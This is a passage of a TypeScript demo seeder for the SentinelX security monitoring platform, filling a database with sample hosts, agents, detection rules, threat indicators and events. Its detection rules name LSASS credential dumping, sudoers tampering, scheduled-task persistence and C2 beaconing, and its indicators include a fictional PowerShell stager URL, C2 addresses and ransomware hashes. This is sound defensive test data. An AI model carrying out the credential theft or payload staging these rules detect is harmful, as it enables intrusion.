import crypto from 'crypto';
import mongoose from 'mongoose';
import { connectDatabase, disconnectDatabase } from '../config/database.js';
import { User } from '../models/User.js';
import { Endpoint } from '../models/Endpoint.js';
import { Agent } from '../models/Agent.js';
import { LogSource } from '../models/LogSource.js';
import { DetectionRule } from '../models/DetectionRule.js';
import { SecurityEvent, EventCategory, EventSeverity } from '../models/SecurityEvent.js';
import { Alert, AlertSeverity, AlertStatus } from '../models/Alert.js';
import { Incident, IncidentStatus, IncidentSeverity, IncidentPriority } from '../models/Incident.js';
import { ThreatFeed } from '../models/ThreatFeed.js';
import { ThreatIndicator } from '../models/ThreatIndicator.js';
import { ThreatIntelMatchLog } from '../models/ThreatIntelMatchLog.js';
import { ThreatHuntQuery } from '../models/ThreatHuntQuery.js';
import { ResponsePlaybook } from '../models/ResponsePlaybook.js';
import { PlaybookExecution } from '../models/PlaybookExecution.js';
import { InvestigationEvidence } from '../models/InvestigationEvidence.js';
import { InvestigationFinding } from '../models/InvestigationFinding.js';
import { GeneratedReport } from '../models/GeneratedReport.js';
import { SecurityNotification } from '../models/SecurityNotification.js';
import { recordAudit } from '../services/auditService.js';

function sha256(input: string): string {
  return crypto.createHash('sha256').update(input).digest('hex');
}

function minutesAgo(mins: number): Date {
  return new Date(Date.now() - mins * 60 * 1000);
}

function hoursAgo(hours: number): Date {
  return new Date(Date.now() - hours * 60 * 60 * 1000);
}

function daysAgo(days: number): Date {
  return new Date(Date.now() - days * 24 * 60 * 60 * 1000);
}

export async function runDemoSeed(): Promise<Record<string, number>> {
  if (process.env.NODE_ENV === 'production') {
    throw new Error('Demo data seeder cannot run in production mode');
  }
  console.log('[DemoSeed] Starting comprehensive SentinelX sample data seeding...');
  const now = new Date();

  const adminUser =
    (await User.findOne({ username: 'admin' })) || (await User.findOne({ status: 'ACTIVE' }));
  const analysts = await User.find({ status: 'ACTIVE' }).limit(5);
  const adminId = adminUser?._id || new mongoose.Types.ObjectId();
  const adminName = adminUser?.username || 'admin';
  const analystNames = analysts.map((u) => u.username);
  const pickAnalyst = (i: number) => analystNames[i % analystNames.length] || adminName;
  const pickAnalystId = (i: number) => analysts[i % analysts.length]?._id || adminId;

  // ---------------------------------------------------------------------------
  // 1. ENDPOINTS (8 realistic enterprise hosts)
  // ---------------------------------------------------------------------------
  const endpointSpecs = [
    {
      endpoint_id: 'ep_demo_win_dc01',
      hostname: 'WIN-DC-01.corp.local',
      os_family: 'windows' as const,
      os_details: { platform: 'Windows Server 2022 Datacenter', release: '21H2', build: '20348.2700', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'Ethernet0', mac_address: '00:50:56:AA:10:01', ipv4: ['10.0.1.10'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'CRITICAL' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: false,
      tags: ['domain-controller', 'tier-0', 'active-directory', 'demo'],
      first_seen_at: daysAgo(90),
      last_seen_at: minutesAgo(1),
    },
    {
      endpoint_id: 'ep_demo_win_fin04',
      hostname: 'WIN-FIN-WKSTN-04',
      os_family: 'windows' as const,
      os_details: { platform: 'Windows 11 Enterprise', release: '23H2', build: '22631.4317', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'Wi-Fi 6', mac_address: 'A4:5E:60:BC:44:04', ipv4: ['10.0.2.44'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'HIGH' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: true,
      tags: ['finance', 'workstation', 'under-review', 'demo'],
      first_seen_at: daysAgo(62),
      last_seen_at: minutesAgo(1),
    },
    {
      endpoint_id: 'ep_demo_win_exec02',
      hostname: 'WIN-EXEC-LAPTOP-02',
      os_family: 'windows' as const,
      os_details: { platform: 'Windows 11 Pro', release: '23H2', build: '22631.4169', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'Thunderbolt Ethernet', mac_address: '3C:22:FB:18:02:18', ipv4: ['10.0.2.18'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'HIGH' as const,
      is_isolated: true,
      is_disabled: false,
      is_investigating: true,
      tags: ['executive', 'isolated', 'laptop', 'demo'],
      first_seen_at: daysAgo(120),
      last_seen_at: minutesAgo(2),
    },
    {
      endpoint_id: 'ep_demo_win_sql01',
      hostname: 'WIN-SQL-PROD-01',
      os_family: 'windows' as const,
      os_details: { platform: 'Windows Server 2022 Standard', release: '21H2', build: '20348.2655', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'Ethernet0', mac_address: '00:50:56:AA:10:25', ipv4: ['10.0.1.25'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'CRITICAL' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: false,
      tags: ['database', 'pci-scope', 'production', 'demo'],
      first_seen_at: daysAgo(140),
      last_seen_at: minutesAgo(1),
    },
    {
      endpoint_id: 'ep_demo_lnx_web01',
      hostname: 'LNX-WEB-DMZ-01',
      os_family: 'linux' as const,
      os_details: { platform: 'Ubuntu 22.04.4 LTS', release: '5.15.0-119-generic', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'eth0', mac_address: '02:42:AC:10:10:12', ipv4: ['10.0.10.12'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'HIGH' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: true,
      tags: ['dmz', 'nginx', 'edge-web', 'demo'],
      first_seen_at: daysAgo(75),
      last_seen_at: minutesAgo(1),
    },
    {
      endpoint_id: 'ep_demo_lnx_k8s03',
      hostname: 'LNX-K8S-NODE-03',
      os_family: 'linux' as const,
      os_details: { platform: 'Ubuntu 24.04 LTS', release: '6.8.0-45-generic', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'ens3', mac_address: '52:54:00:20:33:03', ipv4: ['10.0.20.33'] }],
      environment: 'STAGING' as const,
      criticality: 'MEDIUM' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: false,
      tags: ['kubernetes', 'staging', 'worker-node', 'demo'],
      first_seen_at: daysAgo(45),
      last_seen_at: minutesAgo(3),
    },
    {
      endpoint_id: 'ep_demo_win_hr09',
      hostname: 'WIN-HR-WKSTN-09',
      os_family: 'windows' as const,
      os_details: { platform: 'Windows 11 Enterprise', release: '22H2', build: '22621.4037', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'Ethernet', mac_address: 'D8:9E:F3:09:10:09', ipv4: ['10.0.3.109'] }],
      environment: 'PRODUCTION' as const,
      criticality: 'MEDIUM' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: false,
      tags: ['hr', 'workstation', 'demo'],
      first_seen_at: daysAgo(50),
      last_seen_at: minutesAgo(2),
    },
    {
      endpoint_id: 'ep_demo_lnx_dev01',
      hostname: 'LNX-DEV-BUILD-01',
      os_family: 'linux' as const,
      os_details: { platform: 'Debian 12 (Bookworm)', release: '6.1.0-25-amd64', arch: 'x64' as const },
      network_interfaces: [{ interface_name: 'eth0', mac_address: '08:00:27:30:15:01', ipv4: ['10.0.30.15'] }],
      environment: 'DEVELOPMENT' as const,
      criticality: 'LOW' as const,
      is_isolated: false,
      is_disabled: false,
      is_investigating: false,
      tags: ['ci-cd', 'build-runner', 'development', 'demo'],
      first_seen_at: daysAgo(30),
      last_seen_at: hoursAgo(2),
    },
  ];

  const endpoints: Record<string, any> = {};
  for (const spec of endpointSpecs) {
    const doc = await Endpoint.findOneAndUpdate(
      { endpoint_id: spec.endpoint_id },
      { $set: spec },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    endpoints[spec.endpoint_id] = doc;
  }

  // ---------------------------------------------------------------------------
  // 2. AGENTS (8 agents: 6 ONLINE, 1 DEGRADED, 1 OFFLINE)
  // ---------------------------------------------------------------------------
  const agentSpecs = [
    { agent_id: 'agt_demo_dc01', ep: 'ep_demo_win_dc01', status: 'ONLINE' as const, version: '1.2.4', cpu: 14.2, ram: 186, spool: 0, sent: 48210, batches: 1205, hb: minutesAgo(0.4) },
    { agent_id: 'agt_demo_fin04', ep: 'ep_demo_win_fin04', status: 'ONLINE' as const, version: '1.2.4', cpu: 8.7, ram: 142, spool: 3, sent: 19450, batches: 486, hb: minutesAgo(0.5) },
    { agent_id: 'agt_demo_exec02', ep: 'ep_demo_win_exec02', status: 'ONLINE' as const, version: '1.2.3', cpu: 22.1, ram: 214, spool: 12, sent: 15890, batches: 398, hb: minutesAgo(0.7) },
    { agent_id: 'agt_demo_sql01', ep: 'ep_demo_win_sql01', status: 'ONLINE' as const, version: '1.2.4', cpu: 18.9, ram: 248, spool: 1, sent: 36740, batches: 918, hb: minutesAgo(0.3) },
    { agent_id: 'agt_demo_web01', ep: 'ep_demo_lnx_web01', status: 'DEGRADED' as const, version: '1.2.2', cpu: 64.5, ram: 312, spool: 148, sent: 62300, batches: 1558, hb: minutesAgo(1.2) },
    { agent_id: 'agt_demo_k8s03', ep: 'ep_demo_lnx_k8s03', status: 'ONLINE' as const, version: '1.2.4', cpu: 11.4, ram: 156, spool: 2, sent: 28110, batches: 702, hb: minutesAgo(0.6) },
    { agent_id: 'agt_demo_hr09', ep: 'ep_demo_win_hr09', status: 'ONLINE' as const, version: '1.2.4', cpu: 6.3, ram: 128, spool: 0, sent: 11420, batches: 285, hb: minutesAgo(0.5) },
    { agent_id: 'agt_demo_dev01', ep: 'ep_demo_lnx_dev01', status: 'OFFLINE' as const, version: '1.1.9', cpu: 0, ram: 0, spool: 42, sent: 8940, batches: 223, hb: hoursAgo(2) },
  ];

  const agents: Record<string, any> = {};
  for (const spec of agentSpecs) {
    const epDoc = endpoints[spec.ep];
    const doc = await Agent.findOneAndUpdate(
      { agent_id: spec.agent_id },
      {
        $set: {
          endpoint_id: epDoc._id,
          version: spec.version,
          status: spec.status,
          auth: {
            api_key_hash: sha256(`demo-key-${spec.agent_id}`),
            key_prefix: `sx_demo_${spec.agent_id.slice(-4)}`,
            enrolled_at: epDoc.first_seen_at,
            enrolled_by: adminId,
          },
          health: {
            cpu_usage_pct: spec.cpu,
            ram_usage_mb: spec.ram,
            spool_queue_depth: spec.spool,
            total_events_sent: spec.sent,
            total_batches_sent: spec.batches,
            last_batch_time: spec.hb,
          },
          last_heartbeat_at: spec.hb,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    agents[spec.agent_id] = doc;
    await Endpoint.updateOne({ _id: epDoc._id }, { $set: { active_agent_id: doc._id } });
  }

  // ---------------------------------------------------------------------------
  // 3. LOG SOURCES (12 log sources)
  // ---------------------------------------------------------------------------
  const logSourceSpecs = [
    { source_id: 'src_demo_dc01_sec', name: 'DC-01 Windows Security', description: 'Active Directory auth, Kerberos, and privilege events', agt: 'agt_demo_dc01', provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', os_type: 'windows' as const, is_enabled: true, ids: [4624, 4625, 4672, 4688, 4720, 4768, 4769, 1102] },
    { source_id: 'src_demo_dc01_sys', name: 'DC-01 System Events', description: 'Service installations and system lifecycle events', agt: 'agt_demo_dc01', provider: 'Service Control Manager', channel: 'System', os_type: 'windows' as const, is_enabled: true, ids: [7036, 7045, 7040] },
    { source_id: 'src_demo_fin04_ps', name: 'FIN-04 PowerShell Operational', description: 'Script block logging and encoded command detection', agt: 'agt_demo_fin04', provider: 'Microsoft-Windows-PowerShell', channel: 'Microsoft-Windows-PowerShell/Operational', os_type: 'windows' as const, is_enabled: true, ids: [4103, 4104] },
    { source_id: 'src_demo_fin04_sec', name: 'FIN-04 Windows Security', description: 'Workstation logon and process telemetry', agt: 'agt_demo_fin04', provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', os_type: 'windows' as const, is_enabled: true, ids: [4624, 4625, 4688, 4698] },
    { source_id: 'src_demo_exec02_sysmon', name: 'EXEC-02 Sysmon', description: 'Deep process creation, LSASS access, and network connections', agt: 'agt_demo_exec02', provider: 'Microsoft-Windows-Sysmon', channel: 'Microsoft-Windows-Sysmon/Operational', os_type: 'windows' as const, is_enabled: true, ids: [1, 3, 7, 10, 11, 13] },
    { source_id: 'src_demo_sql01_sec', name: 'SQL-01 Windows Security', description: 'Database host authentication and RDP events', agt: 'agt_demo_sql01', provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', os_type: 'windows' as const, is_enabled: true, ids: [4624, 4625, 4672, 4688] },
    { source_id: 'src_demo_web01_auth', name: 'WEB-DMZ-01 Auth Log', description: 'SSH authentication and sudo elevation audit', agt: 'agt_demo_web01', provider: 'sshd', channel: '/var/log/auth.log', os_type: 'linux' as const, is_enabled: true, ids: [1001, 1002, 1003] },
    { source_id: 'src_demo_web01_nginx', name: 'WEB-DMZ-01 Nginx Access', description: 'Edge HTTP reverse proxy telemetry', agt: 'agt_demo_web01', provider: 'nginx', channel: '/var/log/nginx/access.log', os_type: 'linux' as const, is_enabled: true, ids: [2001, 2002] },
    { source_id: 'src_demo_k8s03_audit', name: 'K8S-03 Linux Auditd', description: 'Kernel syscall and container privilege monitoring', agt: 'agt_demo_k8s03', provider: 'auditd', channel: '/var/log/audit/audit.log', os_type: 'linux' as const, is_enabled: true, ids: [3001, 3002] },
    { source_id: 'src_demo_hr09_sec', name: 'HR-09 Windows Security', description: 'HR endpoint security audit channel', agt: 'agt_demo_hr09', provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', os_type: 'windows' as const, is_enabled: true, ids: [4624, 4625, 4688] },
    { source_id: 'src_demo_dev01_sys', name: 'DEV-01 Syslog', description: 'Build server system logs (currently offline)', agt: 'agt_demo_dev01', provider: 'rsyslog', channel: '/var/log/syslog', os_type: 'linux' as const, is_enabled: false, ids: [4001] },
  ];

  for (const s of logSourceSpecs) {
    await LogSource.findOneAndUpdate(
      { source_id: s.source_id },
      {
        $set: {
          name: s.name,
          description: s.description,
          agent_id: agents[s.agt]._id,
          provider: s.provider,
          channel: s.channel,
          os_type: s.os_type,
          is_enabled: s.is_enabled,
          filter_rules: {
            included_event_ids: s.ids,
            excluded_event_ids: [],
            max_batch_size: 50,
            flush_interval_sec: 5,
          },
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  // ---------------------------------------------------------------------------
  // 4. DETECTION RULES (5 extra rules + update execution_stats on all)
  // ---------------------------------------------------------------------------
  const extraRules = [
    {
      rule_id: 'LNX-SSH-BRUTE-008',
      name: 'SSH Brute Force Attack Detected',
      description: 'Detects 8 or more failed SSH login attempts against a Linux endpoint within 120 seconds.',
      severity: 'HIGH' as const,
      status: 'ENABLED' as const,
      rule_type: 'THRESHOLD_WINDOW' as const,
      confidence: 88,
      detection_logic: {
        query_conditions: { 'event.action': 'ssh_login_failed', 'host.os': 'linux' },
        window_seconds: 120,
        threshold_count: 8,
        group_by_fields: ['network.source_ip', 'host.hostname'],
      },
      mitre_techniques: [{ tactic: 'Credential Access', technique_id: 'T1110.001', technique_name: 'Password Guessing' }],
      suppression_window_sec: 300,
      author: 'SentinelX Detection Engineering',
      version: 2,
    },
    {
      rule_id: 'WIN-LSASS-DUMP-009',
      name: 'Potential LSASS Credential Dumping',
      description: 'Detects suspicious process access or comsvcs.dll minidump targeting lsass.exe memory.',
      severity: 'CRITICAL' as const,
      status: 'ENABLED' as const,
      rule_type: 'SINGLE_EVENT' as const,
      confidence: 95,
      detection_logic: {
        query_conditions: { 'event.code': 4688, 'process.command_line': { contains: 'lsass' } },
        window_seconds: 60,
        threshold_count: 1,
        group_by_fields: ['host.hostname', 'user.name'],
      },
      mitre_techniques: [{ tactic: 'Credential Access', technique_id: 'T1003.001', technique_name: 'LSASS Memory' }],
      suppression_window_sec: 600,
      author: 'SentinelX Detection Engineering',
      version: 1,
    },
    {
      rule_id: 'LNX-SUDO-PRIV-010',
      name: 'Suspicious Sudoers Modification',
      description: 'Monitors unauthorized edits to /etc/sudoers or privilege group membership on production Linux hosts.',
      severity: 'HIGH' as const,
      status: 'TESTING' as const,
      rule_type: 'SINGLE_EVENT' as const,
      confidence: 76,
      detection_logic: {
        query_conditions: { 'event.category': 'privilege', 'host.os': 'linux' },
        window_seconds: 60,
        threshold_count: 1,
        group_by_fields: ['host.hostname', 'user.name'],
      },
      mitre_techniques: [{ tactic: 'Privilege Escalation', technique_id: 'T1548.003', technique_name: 'Sudo and Sudo Caching' }],
      suppression_window_sec: 300,
      author: adminName,
      version: 1,
    },
    {
      rule_id: 'WIN-SCHED-TASK-011',
      name: 'Persistence via Scheduled Task Creation',
      description: 'Detects schtasks.exe or Event 4698 registering a new scheduled task pointing to temp/appdata paths.',
      severity: 'MEDIUM' as const,
      status: 'ENABLED' as const,
      rule_type: 'SINGLE_EVENT' as const,
      confidence: 82,
      detection_logic: {
        query_conditions: { 'event.code': 4698 },
        window_seconds: 60,
        threshold_count: 1,
        group_by_fields: ['host.hostname', 'user.name'],
      },
      mitre_techniques: [{ tactic: 'Persistence', technique_id: 'T1053.005', technique_name: 'Scheduled Task' }],
      suppression_window_sec: 300,
      author: 'SentinelX Detection Engineering',
      version: 1,
    },
    {
      rule_id: 'NET-C2-BEACON-012',
      name: 'Outbound Connection to Known C2 Infrastructure',
      description: 'Flags outbound network telemetry matching active high-confidence C2 threat intelligence indicators.',
      severity: 'CRITICAL' as const,
      status: 'ENABLED' as const,
      rule_type: 'MULTI_EVENT' as const,
      confidence: 96,
      detection_logic: {
        query_conditions: { 'event.category': 'network', 'threat_intel_matches': { exists: true } },
        window_seconds: 300,
        threshold_count: 2,
        group_by_fields: ['host.hostname', 'network.destination_ip'],
      },
      mitre_techniques: [{ tactic: 'Command and Control', technique_id: 'T1071.001', technique_name: 'Web Protocols' }],
      suppression_window_sec: 600,
      author: 'SentinelX Threat Intel Team',
      version: 3,
    },
  ];

  for (const r of extraRules) {
    await DetectionRule.findOneAndUpdate(
      { rule_id: r.rule_id },
      { $set: r },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
  }

  const ruleStats: Record<string, { count: number; mins: number }> = {
    'WIN-BRUTE-FORCE-001': { count: 42, mins: 18 },
    'WIN-POWERSHELL-ENCODED-002': { count: 19, mins: 34 },
    'WIN-SERVICE-CREATED-003': { count: 11, mins: 115 },
    'WIN-LOGON-BURST-SUCCESS-004': { count: 6, mins: 12 },
    'WIN-RDP-SUSPICIOUS-005': { count: 27, mins: 52 },
    'WIN-SECURITY-LOG-CLEARED-006': { count: 3, mins: 190 },
    'WIN-PRIVILEGE-USE-007': { count: 15, mins: 74 },
    'LNX-SSH-BRUTE-008': { count: 58, mins: 9 },
    'WIN-LSASS-DUMP-009': { count: 2, mins: 46 },
    'LNX-SUDO-PRIV-010': { count: 5, mins: 240 },
    'WIN-SCHED-TASK-011': { count: 9, mins: 130 },
    'NET-C2-BEACON-012': { count: 14, mins: 6 },
  };
  for (const [ruleId, st] of Object.entries(ruleStats)) {
    await DetectionRule.updateOne(
      { rule_id: ruleId },
      {
        $set: {
          execution_stats: {
            trigger_count: st.count,
            last_triggered_at: minutesAgo(st.mins),
            last_evaluated_at: minutesAgo(1),
          },
        },
      }
    );
  }

  // ---------------------------------------------------------------------------
  // 5. THREAT FEEDS (4 feeds)
  // ---------------------------------------------------------------------------
  const feedSpecs = [
    {
      name: 'SentinelX Curated C2 Blocklist',
      description: 'Offline-verified command-and-control IPv4 addresses and domains linked to Cobalt Strike and Sliver campaigns.',
      format: 'json' as const,
      sourceType: 'file_upload' as const,
      status: 'active' as const,
      lastImportedAt: hoursAgo(4),
      totalIndicators: 6,
      lastImportStats: { added: 4, updated: 2, skipped: 1, errors: 0 },
      importHistory: [
        { timestamp: hoursAgo(4), importedBy: adminName, added: 4, updated: 2, skipped: 1, status: 'SUCCESS' as const },
        { timestamp: daysAgo(3), importedBy: adminName, added: 2, updated: 0, skipped: 0, status: 'SUCCESS' as const },
      ],
    },
    {
      name: 'Ransomware Infrastructure STIX Bundle',
      description: 'STIX 2.1 bundle of known ransomware dropper hashes, staging URLs, and exfiltration domains.',
      format: 'stix' as const,
      sourceType: 'file_upload' as const,
      status: 'active' as const,
      lastImportedAt: hoursAgo(10),
      totalIndicators: 5,
      lastImportStats: { added: 5, updated: 0, skipped: 0, errors: 0 },
      importHistory: [
        { timestamp: hoursAgo(10), importedBy: pickAnalyst(1), added: 5, updated: 0, skipped: 0, status: 'SUCCESS' as const },
      ],
    },
    {
      name: 'Internal SOC Phishing & Scanner CSV',
      description: 'Analyst-submitted phishing domains and aggressive external port scanners observed in DMZ logs.',
      format: 'csv' as const,
      sourceType: 'local_paste' as const,
      status: 'active' as const,
      lastImportedAt: daysAgo(1),
      totalIndicators: 5,
      lastImportStats: { added: 3, updated: 1, skipped: 2, errors: 0 },
      importHistory: [
        { timestamp: daysAgo(1), importedBy: pickAnalyst(2), added: 3, updated: 1, skipped: 2, status: 'PARTIAL' as const },
      ],
    },
    {
      name: 'Legacy Malware Hashes Archive',
      description: 'Deprecated MD5 hash archive retained for historical incident correlation.',
      format: 'csv' as const,
      sourceType: 'optional_url' as const,
      status: 'disabled' as const,
      lastImportedAt: daysAgo(14),
      totalIndicators: 2,
      lastImportStats: { added: 2, updated: 0, skipped: 0, errors: 0 },
      importHistory: [
        { timestamp: daysAgo(14), importedBy: adminName, added: 2, updated: 0, skipped: 0, status: 'SUCCESS' as const },
      ],
    },
  ];

  const feeds: Record<string, any> = {};
  for (const f of feedSpecs) {
    const doc = await ThreatFeed.findOneAndUpdate(
      { name: f.name },
      { $set: f },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    feeds[f.name] = doc;
  }

  // ---------------------------------------------------------------------------
  // 6. THREAT INDICATORS (18 IOCs)
  // ---------------------------------------------------------------------------
  const iocSpecs = [
    { type: 'ipv4' as const, value: '185.220.101.42', classification: 'c2' as const, severity: 'critical' as const, confidence: 97, status: 'active' as const, source: 'SentinelX Curated C2 Blocklist', feed: 'SentinelX Curated C2 Blocklist', mitre: ['T1071.001'], tags: ['cobalt-strike', 'tor-exit', 'beacon'], matches: 14, lastMatchMins: 6 },
    { type: 'ipv4' as const, value: '91.214.124.88', classification: 'c2' as const, severity: 'high' as const, confidence: 91, status: 'active' as const, source: 'SentinelX Curated C2 Blocklist', feed: 'SentinelX Curated C2 Blocklist', mitre: ['T1090'], tags: ['sliver-c2', 'proxy'], matches: 7, lastMatchMins: 28 },
    { type: 'ipv4' as const, value: '45.155.205.233', classification: 'scanner' as const, severity: 'medium' as const, confidence: 84, status: 'active' as const, source: 'Internal SOC Phishing & Scanner CSV', feed: 'Internal SOC Phishing & Scanner CSV', mitre: ['T1595.001'], tags: ['ssh-brute', 'masscan'], matches: 22, lastMatchMins: 9 },
    { type: 'ipv4' as const, value: '198.51.100.77', classification: 'phishing' as const, severity: 'high' as const, confidence: 80, status: 'active' as const, source: 'Internal SOC Phishing & Scanner CSV', feed: 'Internal SOC Phishing & Scanner CSV', mitre: ['T1566'], tags: ['credential-harvest'], matches: 4, lastMatchMins: 140 },
    { type: 'ipv4' as const, value: '203.0.113.19', classification: 'scanner' as const, severity: 'low' as const, confidence: 62, status: 'expired' as const, source: 'Internal SOC Phishing & Scanner CSV', feed: 'Internal SOC Phishing & Scanner CSV', mitre: ['T1046'], tags: ['recon'], matches: 1, lastMatchMins: 3200 },
    { type: 'domain' as const, value: 'update-cdn-security.invalid', classification: 'c2' as const, severity: 'critical' as const, confidence: 95, status: 'active' as const, source: 'SentinelX Curated C2 Blocklist', feed: 'SentinelX Curated C2 Blocklist', mitre: ['T1071.004'], tags: ['dns-beacon', 'spoof'], matches: 9, lastMatchMins: 15 },
    { type: 'domain' as const, value: 'payroll-portal-verify.example', classification: 'phishing' as const, severity: 'high' as const, confidence: 89, status: 'active' as const, source: 'Internal SOC Phishing & Scanner CSV', feed: 'Internal SOC Phishing & Scanner CSV', mitre: ['T1566.002'], tags: ['phishing', 'hr-target'], matches: 5, lastMatchMins: 95 },
    { type: 'domain' as const, value: 'telemetry-sync-node.test', classification: 'malware' as const, severity: 'high' as const, confidence: 86, status: 'active' as const, source: 'SentinelX Curated C2 Blocklist', feed: 'SentinelX Curated C2 Blocklist', mitre: ['T1105'], tags: ['dropper', 'staging'], matches: 3, lastMatchMins: 210 },
    { type: 'domain' as const, value: 'safe-analytics-cdn.example', classification: 'suspicious' as const, severity: 'info' as const, confidence: 20, status: 'false_positive' as const, source: 'manual', feed: null, mitre: [], tags: ['benign', 'verified-fp'], matches: 0, lastMatchMins: null },
    { type: 'url' as const, value: 'https://update-cdn-security.invalid/stage/payload.ps1', classification: 'malware' as const, severity: 'critical' as const, confidence: 98, status: 'active' as const, source: 'Ransomware Infrastructure STIX Bundle', feed: 'Ransomware Infrastructure STIX Bundle', mitre: ['T1059.001', 'T1105'], tags: ['powershell', 'stager'], matches: 4, lastMatchMins: 34 },
    { type: 'url' as const, value: 'https://payroll-portal-verify.example/auth/sso', classification: 'phishing' as const, severity: 'high' as const, confidence: 90, status: 'active' as const, source: 'Internal SOC Phishing & Scanner CSV', feed: 'Internal SOC Phishing & Scanner CSV', mitre: ['T1566.002'], tags: ['sso-phish'], matches: 2, lastMatchMins: 185 },
    { type: 'sha256' as const, value: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855', classification: 'ransomware' as const, severity: 'critical' as const, confidence: 99, status: 'active' as const, source: 'Ransomware Infrastructure STIX Bundle', feed: 'Ransomware Infrastructure STIX Bundle', mitre: ['T1486'], tags: ['lockbit-pattern', 'encryptor'], matches: 2, lastMatchMins: 48 },
    { type: 'sha256' as const, value: '2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824', classification: 'malware' as const, severity: 'high' as const, confidence: 93, status: 'active' as const, source: 'Ransomware Infrastructure STIX Bundle', feed: 'Ransomware Infrastructure STIX Bundle', mitre: ['T1003.001'], tags: ['cred-dumper', 'lsass'], matches: 3, lastMatchMins: 46 },
    { type: 'sha256' as const, value: '8d969eef6ecad3c29a3a629280e686cf0c3f5d5a86aff3ca12020c923adc6c92', classification: 'suspicious' as const, severity: 'medium' as const, confidence: 72, status: 'active' as const, source: 'SentinelX Curated C2 Blocklist', feed: 'SentinelX Curated C2 Blocklist', mitre: ['T1059'], tags: ['packed-binary'], matches: 1, lastMatchMins: 320 },
    { type: 'md5' as const, value: '5d41402abc4b2a76b9719d911017c592', classification: 'malware' as const, severity: 'medium' as const, confidence: 75, status: 'active' as const, source: 'Legacy Malware Hashes Archive', feed: 'Legacy Malware Hashes Archive', mitre: ['T1204'], tags: ['legacy', 'trojan'], matches: 1, lastMatchMins: 840 },
    { type: 'md5' as const, value: '098f6bcd4621d373cade4e832627b4f6', classification: 'other' as const, severity: 'low' as const, confidence: 55, status: 'revoked' as const, source: 'Legacy Malware Hashes Archive', feed: 'Legacy Malware Hashes Archive', mitre: [], tags: ['archived'], matches: 0, lastMatchMins: null },
    { type: 'filename' as const, value: 'svchost_updater.exe', classification: 'ransomware' as const, severity: 'critical' as const, confidence: 94, status: 'active' as const, source: 'Ransomware Infrastructure STIX Bundle', feed: 'Ransomware Infrastructure STIX Bundle', mitre: ['T1036.005'], tags: ['masquerading', 'persistence'], matches: 5, lastMatchMins: 41 },
    { type: 'filename' as const, value: 'invoice_q4_macro.xlsm', classification: 'phishing' as const, severity: 'high' as const, confidence: 88, status: 'active' as const, source: 'Ransomware Infrastructure STIX Bundle', feed: 'Ransomware Infrastructure STIX Bundle', mitre: ['T1566.001'], tags: ['macro', 'initial-access'], matches: 3, lastMatchMins: 112 },
  ];

  const iocs: any[] = [];
  for (const spec of iocSpecs) {
    const feedId = spec.feed ? feeds[spec.feed]?._id || null : null;
    const doc = await ThreatIndicator.findOneAndUpdate(
      { type: spec.type, normalizedValue: spec.value.toLowerCase() },
      {
        $set: {
          value: spec.value,
          classification: spec.classification,
          severity: spec.severity,
          confidence: spec.confidence,
          status: spec.status,
          source: spec.source,
          feedId,
          mitreTechniques: spec.mitre,
          tags: spec.tags,
          notes: [
            {
              author: adminName,
              content: `Seeded threat indicator (${spec.classification}) verified during SOC demo baseline.`,
              createdAt: daysAgo(2),
            },
          ],
          firstSeen: daysAgo(12),
          lastSeen: spec.lastMatchMins !== null ? minutesAgo(spec.lastMatchMins) : daysAgo(5),
          expiresAt: spec.status === 'expired' ? daysAgo(1) : new Date(now.getTime() + 60 * 24 * 60 * 60 * 1000),
          matchCount: spec.matches,
          lastMatchedAt: spec.lastMatchMins !== null ? minutesAgo(spec.lastMatchMins) : null,
          createdBy: adminName,
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    iocs.push(doc);
  }

  // ---------------------------------------------------------------------------
  // 7. SECURITY EVENTS (180 realistic events spread over last 24h)
  // ---------------------------------------------------------------------------
  const eventTemplates: Array<{
    code: number;
    action: string;
    category: EventCategory;
    severity: EventSeverity;
    provider: string;
    channel: string;
    ep: string;
    agt: string;
    user: string;
    domain: string;
    proc?: { name: string; path: string; command_line: string; parent_name: string };
    net?: { source_ip: string; source_port: number; destination_ip: string; destination_port: number; protocol: string };
    msg: string;
    iocIdx?: number;
  }> = [
    {
      code: 4624, action: 'logon_success', category: 'authentication', severity: 'INFORMATIONAL',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01',
      user: 'j.patel', domain: 'CORP', net: { source_ip: '10.0.2.44', source_port: 51420, destination_ip: '10.0.1.10', destination_port: 445, protocol: 'TCP' },
      msg: 'An account was successfully logged on (Logon Type 3 - Network)',
    },
    {
      code: 4625, action: 'logon_failed', category: 'authentication', severity: 'HIGH',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01',
      user: 'Administrator', domain: 'CORP', net: { source_ip: '45.155.205.233', source_port: 44102, destination_ip: '10.0.1.10', destination_port: 3389, protocol: 'TCP' },
